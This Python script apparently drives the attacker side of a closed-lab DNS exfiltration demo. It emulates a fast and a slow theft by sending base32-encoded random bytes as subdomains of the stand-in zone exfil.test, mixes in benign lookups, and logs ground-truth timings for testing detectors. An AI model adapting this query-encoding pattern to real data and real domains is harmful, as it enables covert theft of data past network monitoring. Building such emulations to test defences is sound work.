"""Attacking client of the CENTRAL DNS SERVER demo (lab/docker-compose.server.yml). CLOSED lab only.

An on-the-wire EMULATION of DNS exfiltration, not a real tunnel tool: the "stolen" data is random bytes
from os.urandom, made here and thrown away. It is base32-encoded into names under exfil.test, which the
lab server answers with NXDOMAIN; nothing leaves the lab network. Besides the attack it browses like the
normal clients (benign.py), so the PC has ordinary traffic too.

Schedule (seconds after start; all set by the environment):
  FAST_AT    a fast theft: FAST_SECONDS of dense encoded names (the shape Rapide watches)
  SLOW_AT    a slow theft: SLOW_PER_HOUR new encoded names each hour until the end (the shape Patient
             watches; Patient judges only after the 24-hour learning of this PC)
Each phase is written to /out/attacker.jsonl with its start and end time: the ground truth of the demo.
"""
import base64
import json
import os
import random
import subprocess
import time

RESOLVER = os.environ.get("RESOLVER", "10.55.0.2")
DOMAINS = [d for d in os.environ.get("DOMAINS", "b5.test").split(",") if d]
RUN_SECONDS = int(os.environ.get("RUN_SECONDS", "4500"))
FAST_AT, FAST_SECONDS, FAST_RATE = (int(os.environ.get(k, v)) for k, v in
                                    (("FAST_AT", "2400"), ("FAST_SECONDS", "300"), ("FAST_RATE", "10")))
SLOW_AT, SLOW_PER_HOUR = int(os.environ.get("SLOW_AT", "88200")), int(os.environ.get("SLOW_PER_HOUR", "8"))
HOSTS = ["www", "mail", "api", "app", "login", "static", "img", "chat"]
OUT = "/out/attacker.jsonl"


def note(**k):
    with open(OUT, "a") as h:
        h.write(json.dumps({"ts": time.time(), **k}) + "\n")


def b32(n):
    return base64.b32encode(os.urandom(n)).decode().rstrip("=").lower()


def dig_many(names, qtype="A"):
    """Ask many names with one dig process (batch file): fast enough for the dense phase."""
    batch = "/tmp/batch.txt"
    with open(batch, "w") as h:
        h.write("".join(f"{n} {qtype} +tries=1 +time=1\n" for n in names))
    subprocess.run(["dig", f"@{RESOLVER}", "-f", batch], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def browse():
    dom = random.choice(DOMAINS)
    dig_many([f"{h}.{dom}" for h in random.sample(HOSTS, k=random.randint(1, 4))], random.choice(["A", "AAAA", "HTTPS"]))


def main():
    if os.environ.get("RUN") != "1":                   # idle until started deliberately
        while True:
            time.sleep(3600)
    start = time.time()
    note(event="start", run_seconds=RUN_SECONDS, fast_at=FAST_AT, fast_seconds=FAST_SECONDS, slow_at=SLOW_AT)
    fast_done, seq, next_slow = False, 0, start + SLOW_AT
    while time.time() < start + RUN_SECONDS:
        now = time.time() - start
        if not fast_done and now >= FAST_AT:
            note(event="fast_begin")
            end = time.time() + FAST_SECONDS
            while time.time() < end:
                t = time.time()
                dig_many([f"{b32(18)}.{b32(12)}.{seq + k}.f.exfil.test" for k in range(FAST_RATE)])
                seq += FAST_RATE
                time.sleep(max(0.0, 1.0 - (time.time() - t)))
            note(event="fast_end", queries=seq)
            fast_done = True
        if time.time() >= next_slow and time.time() < start + RUN_SECONDS:
            note(event="slow_hour_begin")
            for _ in range(SLOW_PER_HOUR):
                dig_many([f"{b32(14)}.s.exfil.test"], "TXT")
                time.sleep(random.uniform(60, 400))
            note(event="slow_hour_end")
            next_slow += 3600
        browse()
        time.sleep(random.uniform(10, 120))
    note(event="done")


if __name__ == "__main__":
    main()
